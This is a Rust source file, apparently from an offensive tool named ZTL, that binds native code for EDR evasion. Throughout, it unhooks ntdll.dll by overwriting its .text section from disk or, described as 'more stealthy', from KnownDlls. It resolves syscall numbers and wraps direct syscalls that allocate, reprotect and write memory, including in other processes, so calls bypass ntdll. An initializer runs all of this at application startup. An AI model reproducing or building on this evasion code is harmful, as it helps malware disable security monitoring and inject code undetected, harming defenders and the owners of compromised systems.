//! Native C/C++ FFI Module for ZTL
//!
//! This module provides Rust bindings to native C/C++ code for advanced
//! stealth techniques that benefit from low-level access.
//!
//! ## Available Functions
//!
//! - `unhook_ntdll()` - Remove all EDR hooks from ntdll.dll
//! - `unhook_ntdll_from_knowndlls()` - More stealthy unhooking via KnownDlls
//! - `unhook_single_function()` - Unhook a specific NT function
//! - `check_if_hooked()` - Check if a function is hooked
//!
//! ## Usage
//!
//! ```rust,ignore
//! use crate::native;
//!
//! // Unhook all of ntdll
//! if native::unhook_ntdll() {
//!     println!("NTDLL unhooked successfully!");
//! }
//!
//! // Or unhook a specific function
//! native::unhook_function("NtAllocateVirtualMemory");
//! ```

use std::ffi::CString;

// Link to the native library compiled by build.rs
#[cfg(target_os = "windows")]
#[link(name = "ztl_native", kind = "static")]
extern "C" {
    fn unhook_ntdll() -> i32;
    fn unhook_ntdll_from_knowndlls() -> i32;
    fn unhook_single_function(function_name: *const i8) -> i32;
    fn check_if_hooked(function_name: *const i8) -> i32;
    fn get_unhook_status() -> i32;
}

/// Result of unhooking operation
#[derive(Debug, Clone, PartialEq)]
pub enum UnhookResult {
    /// Successfully unhooked
    Success,
    /// Already unhooked (no action needed)
    AlreadyUnhooked,
    /// Failed to read ntdll from disk
    DiskReadFailed,
    /// Failed to get ntdll handle
    HandleFailed,
    /// Failed to find .text section
    SectionNotFound,
    /// Failed to change memory protection
    ProtectionFailed,
    /// KnownDlls open failed
    KnownDllsFailed,
    /// Unknown error
    UnknownError(i32),
    /// Not supported on this platform
    NotSupported,
}

impl std::fmt::Display for UnhookResult {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            UnhookResult::Success => write!(f, "NTDLL unhooked successfully"),
            UnhookResult::AlreadyUnhooked => write!(f, "NTDLL already unhooked"),
            UnhookResult::DiskReadFailed => write!(f, "Failed to read ntdll from disk"),
            UnhookResult::HandleFailed => write!(f, "Failed to get ntdll handle"),
            UnhookResult::SectionNotFound => write!(f, "Could not find .text section"),
            UnhookResult::ProtectionFailed => write!(f, "Failed to change memory protection"),
            UnhookResult::KnownDllsFailed => write!(f, "Failed to open KnownDlls"),
            UnhookResult::UnknownError(code) => write!(f, "Unknown error: {}", code),
            UnhookResult::NotSupported => write!(f, "Not supported on this platform"),
        }
    }
}

/// Convert C return code to UnhookResult
fn code_to_result(code: i32) -> UnhookResult {
    match code {
        1 => UnhookResult::Success,
        0 => UnhookResult::AlreadyUnhooked,
        -1 => UnhookResult::DiskReadFailed,
        -2 => UnhookResult::HandleFailed,
        -3 => UnhookResult::SectionNotFound,
        -4 => UnhookResult::ProtectionFailed,
        -5 | -6 | -7 | -8 => UnhookResult::KnownDllsFailed,
        other => UnhookResult::UnknownError(other),
    }
}

/// Unhook ntdll.dll by reading a clean copy from disk
///
/// This function:
/// 1. Reads clean ntdll.dll from C:\Windows\System32\
/// 2. Parses PE headers to find .text section
/// 3. Overwrites hooked .text with clean bytes
///
/// # Returns
///
/// - `UnhookResult::Success` - All hooks removed
/// - `UnhookResult::AlreadyUnhooked` - Previously unhooked
/// - `UnhookResult::*` - Various failure reasons
///
/// # Example
///
/// ```rust,ignore
/// use crate::native::ntdll_unhook;
///
/// match ntdll_unhook() {
///     UnhookResult::Success => println!("Unhooked!"),
///     UnhookResult::AlreadyUnhooked => println!("Already clean"),
///     err => println!("Failed: {}", err),
/// }
/// ```
#[cfg(target_os = "windows")]
pub fn ntdll_unhook() -> UnhookResult {
    unsafe {
        let result = unhook_ntdll();
        log::info!("[Native] unhook_ntdll() returned: {}", result);
        code_to_result(result)
    }
}

#[cfg(not(target_os = "windows"))]
pub fn ntdll_unhook() -> UnhookResult {
    UnhookResult::NotSupported
}

/// Unhook ntdll from KnownDlls section (more stealthy)
///
/// Instead of reading from disk, this opens the ntdll section object
/// from \KnownDlls\, which can evade file system monitoring.
///
/// # Returns
///
/// Same as `ntdll_unhook()`
#[cfg(target_os = "windows")]
pub fn ntdll_unhook_knowndlls() -> UnhookResult {
    unsafe {
        let result = unhook_ntdll_from_knowndlls();
        log::info!("[Native] unhook_ntdll_from_knowndlls() returned: {}", result);
        code_to_result(result)
    }
}

#[cfg(not(target_os = "windows"))]
pub fn ntdll_unhook_knowndlls() -> UnhookResult {
    UnhookResult::NotSupported
}

/// Unhook a single NT function
///
/// Useful for targeted unhooking without affecting the entire .text section.
///
/// # Arguments
///
/// * `function_name` - Name of the function (e.g., "NtAllocateVirtualMemory")
///
/// # Returns
///
/// - `true` if successfully unhooked
/// - `false` if failed
#[cfg(target_os = "windows")]
pub fn unhook_function(function_name: &str) -> bool {
    let c_name = match CString::new(function_name) {
        Ok(s) => s,
        Err(_) => return false,
    };
    
    unsafe {
        let result = unhook_single_function(c_name.as_ptr());
        log::debug!("[Native] unhook_single_function({}) returned: {}", function_name, result);
        result == 1
    }
}

#[cfg(not(target_os = "windows"))]
pub fn unhook_function(_function_name: &str) -> bool {
    false
}

/// Check if a specific NT function is hooked
///
/// # Arguments
///
/// * `function_name` - Name of the function to check
///
/// # Returns
///
/// - `Some(true)` if function is hooked
/// - `Some(false)` if function is not hooked
/// - `None` if check failed
#[cfg(target_os = "windows")]
pub fn is_function_hooked(function_name: &str) -> Option<bool> {
    let c_name = match CString::new(function_name) {
        Ok(s) => s,
        Err(_) => return None,
    };
    
    unsafe {
        match check_if_hooked(c_name.as_ptr()) {
            0 => Some(false),
            1 => Some(true),
            _ => None,
        }
    }
}

#[cfg(not(target_os = "windows"))]
pub fn is_function_hooked(_function_name: &str) -> Option<bool> {
    None
}

/// Get current unhook status
///
/// # Returns
///
/// - `1` = Successfully unhooked
/// - `0` = Not yet unhooked
/// - `-1` = Failed
#[cfg(target_os = "windows")]
pub fn get_status() -> i32 {
    unsafe { get_unhook_status() }
}

#[cfg(not(target_os = "windows"))]
pub fn get_status() -> i32 {
    0
}

/// Initialize native stealth modules
///
/// This should be called early in the application startup.
/// It will attempt to unhook ntdll to remove EDR hooks.
///
/// # Returns
///
/// `true` if initialization was successful
pub fn init() -> bool {
    log::info!("[Native] Initializing native stealth modules...");
    
    #[cfg(target_os = "windows")]
    {
        // Try KnownDlls method first (more stealthy)
        match ntdll_unhook_knowndlls() {
            UnhookResult::Success => {
                log::info!("[Native] NTDLL unhooked via KnownDlls");
                return true;
            }
            UnhookResult::AlreadyUnhooked => {
                log::info!("[Native] NTDLL already unhooked");
                return true;
            }
            err => {
                log::warn!("[Native] KnownDlls method failed: {}, trying disk method", err);
            }
        }
        
        // Fall back to disk method
        match ntdll_unhook() {
            UnhookResult::Success => {
                log::info!("[Native] NTDLL unhooked via disk read");
                true
            }
            UnhookResult::AlreadyUnhooked => {
                log::info!("[Native] NTDLL already unhooked");
                true
            }
            err => {
                log::error!("[Native] Failed to unhook NTDLL: {}", err);
                false
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    {
        log::info!("[Native] NTDLL unhooking not applicable on this platform");
        true
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    
    #[test]
    fn test_unhook_result_display() {
        assert_eq!(format!("{}", UnhookResult::Success), "NTDLL unhooked successfully");
        assert_eq!(format!("{}", UnhookResult::NotSupported), "Not supported on this platform");
    }
    
    #[test]
    fn test_code_to_result() {
        assert_eq!(code_to_result(1), UnhookResult::Success);
        assert_eq!(code_to_result(0), UnhookResult::AlreadyUnhooked);
        assert_eq!(code_to_result(-1), UnhookResult::DiskReadFailed);
        assert_eq!(code_to_result(-999), UnhookResult::UnknownError(-999));
    }
}

// =============================================================================
// DIRECT SYSCALLS (ASM-based)
// =============================================================================
// These functions use pure ASM stubs to execute syscalls directly,
// completely bypassing ntdll.dll even if it's not unhooked.
// =============================================================================

#[cfg(target_os = "windows")]
#[link(name = "ztl_native", kind = "static")]
extern "C" {
    // Direct syscalls initialization
    fn init_direct_syscalls() -> i32;
    fn get_syscall_count() -> i32;
    fn get_ssn(function_name: *const i8) -> u32;
    fn is_direct_syscalls_ready() -> i32;
    
    // Direct syscall wrappers
    fn direct_NtAllocateVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut *mut std::ffi::c_void,
        zero_bits: usize,
        region_size: *mut usize,
        allocation_type: u32,
        protect: u32,
    ) -> i32;
    
    fn direct_NtProtectVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut *mut std::ffi::c_void,
        region_size: *mut usize,
        new_protect: u32,
        old_protect: *mut u32,
    ) -> i32;
    
    fn direct_NtWriteVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut std::ffi::c_void,
        buffer: *const std::ffi::c_void,
        bytes_to_write: usize,
        bytes_written: *mut usize,
    ) -> i32;
    
    fn direct_NtFreeVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut *mut std::ffi::c_void,
        region_size: *mut usize,
        free_type: u32,
    ) -> i32;
    
    fn direct_NtClose(handle: *mut std::ffi::c_void) -> i32;
}

/// Direct syscalls module
/// 
/// Provides pure ASM-based syscall execution that completely bypasses ntdll.dll
pub mod direct_syscall {
    use super::*;
    use std::ffi::CString;
    
    /// Initialize direct syscalls by resolving SSNs
    /// 
    /// Returns the number of successfully resolved syscalls
    #[cfg(target_os = "windows")]
    pub fn init() -> i32 {
        unsafe {
            let count = init_direct_syscalls();
            log::info!("[DirectSyscall] Initialized {} syscalls via ASM stubs", count);
            count
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn init() -> i32 {
        0
    }
    
    /// Check if direct syscalls are ready to use
    #[cfg(target_os = "windows")]
    pub fn is_ready() -> bool {
        unsafe { is_direct_syscalls_ready() == 1 }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn is_ready() -> bool {
        false
    }
    
    /// Get the syscall number (SSN) for a function
    #[cfg(target_os = "windows")]
    pub fn get_syscall_number(function_name: &str) -> Option<u32> {
        let c_name = CString::new(function_name).ok()?;
        unsafe {
            let ssn = get_ssn(c_name.as_ptr());
            if ssn != 0xFFFFFFFF {
                Some(ssn)
            } else {
                None
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn get_syscall_number(_function_name: &str) -> Option<u32> {
        None
    }
    
    /// Get count of resolved syscalls
    #[cfg(target_os = "windows")]
    pub fn count() -> i32 {
        unsafe { get_syscall_count() }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn count() -> i32 {
        0
    }
    
    // Memory allocation constants
    pub const MEM_COMMIT: u32 = 0x1000;
    pub const MEM_RESERVE: u32 = 0x2000;
    pub const MEM_RELEASE: u32 = 0x8000;
    pub const PAGE_READWRITE: u32 = 0x04;
    pub const PAGE_EXECUTE_READWRITE: u32 = 0x40;
    pub const PAGE_EXECUTE_READ: u32 = 0x20;
    
    /// Allocate virtual memory using direct syscall
    #[cfg(target_os = "windows")]
    pub fn allocate_memory(
        process_handle: *mut std::ffi::c_void,
        size: usize,
        protect: u32,
    ) -> Result<*mut std::ffi::c_void, i32> {
        unsafe {
            let mut base_address: *mut std::ffi::c_void = std::ptr::null_mut();
            let mut region_size = size;
            
            let status = direct_NtAllocateVirtualMemory(
                process_handle,
                &mut base_address,
                0,
                &mut region_size,
                MEM_COMMIT | MEM_RESERVE,
                protect,
            );
            
            if status >= 0 {
                Ok(base_address)
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn allocate_memory(
        _process_handle: *mut std::ffi::c_void,
        _size: usize,
        _protect: u32,
    ) -> Result<*mut std::ffi::c_void, i32> {
        Err(-1)
    }
    
    /// Change memory protection using direct syscall
    #[cfg(target_os = "windows")]
    pub fn protect_memory(
        process_handle: *mut std::ffi::c_void,
        address: *mut std::ffi::c_void,
        size: usize,
        new_protect: u32,
    ) -> Result<u32, i32> {
        unsafe {
            let mut base_address = address;
            let mut region_size = size;
            let mut old_protect: u32 = 0;
            
            let status = direct_NtProtectVirtualMemory(
                process_handle,
                &mut base_address,
                &mut region_size,
                new_protect,
                &mut old_protect,
            );
            
            if status >= 0 {
                Ok(old_protect)
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn protect_memory(
        _process_handle: *mut std::ffi::c_void,
        _address: *mut std::ffi::c_void,
        _size: usize,
        _new_protect: u32,
    ) -> Result<u32, i32> {
        Err(-1)
    }
    
    /// Write to process memory using direct syscall
    #[cfg(target_os = "windows")]
    pub fn write_memory(
        process_handle: *mut std::ffi::c_void,
        address: *mut std::ffi::c_void,
        buffer: &[u8],
    ) -> Result<usize, i32> {
        unsafe {
            let mut bytes_written: usize = 0;
            
            let status = direct_NtWriteVirtualMemory(
                process_handle,
                address,
                buffer.as_ptr() as *const std::ffi::c_void,
                buffer.len(),
                &mut bytes_written,
            );
            
            if status >= 0 {
                Ok(bytes_written)
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn write_memory(
        _process_handle: *mut std::ffi::c_void,
        _address: *mut std::ffi::c_void,
        _buffer: &[u8],
    ) -> Result<usize, i32> {
        Err(-1)
    }
    
    /// Free virtual memory using direct syscall
    #[cfg(target_os = "windows")]
    pub fn free_memory(
        process_handle: *mut std::ffi::c_void,
        address: *mut std::ffi::c_void,
    ) -> Result<(), i32> {
        unsafe {
            let mut base_address = address;
            let mut region_size: usize = 0;
            
            let status = direct_NtFreeVirtualMemory(
                process_handle,
                &mut base_address,
                &mut region_size,
                MEM_RELEASE,
            );
            
            if status >= 0 {
                Ok(())
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn free_memory(
        _process_handle: *mut std::ffi::c_void,
        _address: *mut std::ffi::c_void,
    ) -> Result<(), i32> {
        Err(-1)
    }
    
    /// Close a handle using direct syscall
    #[cfg(target_os = "windows")]
    pub fn close_handle(handle: *mut std::ffi::c_void) -> Result<(), i32> {
        unsafe {
            let status = direct_NtClose(handle);
            if status >= 0 {
                Ok(())
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn close_handle(_handle: *mut std::ffi::c_void) -> Result<(), i32> {
        Err(-1)
    }
}

/// Initialize all native stealth modules including direct syscalls
pub fn init_all() -> bool {
    log::info!("[Native] Initializing ALL native stealth modules...");
    
    // First init unhooking
    let unhook_ok = init();
    
    // Then init direct syscalls
    #[cfg(target_os = "windows")]
    {
        let syscall_count = direct_syscall::init();
        log::info!("[Native] Direct syscalls: {} resolved", syscall_count);
        
        // Log some SSNs for verification
        if let Some(ssn) = direct_syscall::get_syscall_number("NtAllocateVirtualMemory") {
            log::info!("[Native] NtAllocateVirtualMemory SSN: 0x{:X}", ssn);
        }
        if let Some(ssn) = direct_syscall::get_syscall_number("NtProtectVirtualMemory") {
            log::info!("[Native] NtProtectVirtualMemory SSN: 0x{:X}", ssn);
        }
    }
    
    unhook_ok
}
